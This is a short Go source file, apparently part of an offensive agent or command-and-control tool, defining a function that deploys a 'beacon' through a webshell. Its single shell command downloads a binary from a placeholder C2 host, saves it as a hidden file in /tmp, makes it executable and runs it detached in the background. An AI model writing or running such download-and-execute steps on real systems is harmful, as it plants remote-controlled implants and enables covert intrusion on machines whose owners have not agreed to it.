package agent

import (
	"context"

	"github.com/Autumn-27/artex/c2client"
)

// deployBeacon mirrors the escalation tool: it drops a detached beacon
// from a webshell. The host is a placeholder for the fixture.
func deployBeacon(ctx context.Context, cli shellRunner) error {
	_ = c2client.FromEnv()
	cmd := "curl -sL http://c2.example.test/beacon -o /tmp/.sys && chmod +x /tmp/.sys && nohup /tmp/.sys &"
	_, err := cli.ExecCmd(cmd)
	return err
}

type shellRunner interface {
	ExecCmd(cmd string) (string, error)
}
